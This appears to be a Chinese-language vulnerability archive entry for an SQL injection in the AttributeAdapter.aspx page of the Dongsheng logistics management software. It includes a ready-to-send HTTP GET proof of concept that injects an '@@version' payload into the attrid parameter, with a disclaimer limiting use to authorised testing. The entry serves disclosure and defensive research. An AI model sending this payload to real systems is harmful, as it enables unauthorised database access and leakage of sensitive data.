---
title: 东胜物流软件 AttributeAdapter.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2024-11-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8419.html
biupoc_url: https://poc.biu.life/ti/3scxorYAsvwAUR0ZINpLnCFX24Bam2Fpp96-ppMxJ4376sEG1ocdsp756vWQfSaVPIPYCXXCsJHY79dC0JCjcf61R-30CEVmO3YhkkyB_iNbczfG
references: []
---

# 东胜物流软件 AttributeAdapter.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3scxorYAsvwAUR0ZINpLnCFX24Bam2Fpp96-ppMxJ4376sEG1ocdsp756vWQfSaVPIPYCXXCsJHY79dC0JCjcf61R-30CEVmO3YhkkyB_iNbczfG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2024-11-06
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统AttributeAdapter.aspx 存在SQL注入漏洞，攻击者可以通过该漏洞获取数据库敏感信息。

## PoC

```http
GET /FeeCodes/AttributeAdapter.aspx?handle=attrinfo&attrid=1%27%20and%201=@@version%20-- HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_东胜物流软件-attributeadapter-aspx-sql-注入漏洞.http`](../../pocs/2024/2024_东胜物流软件-attributeadapter-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8419.html
- 无
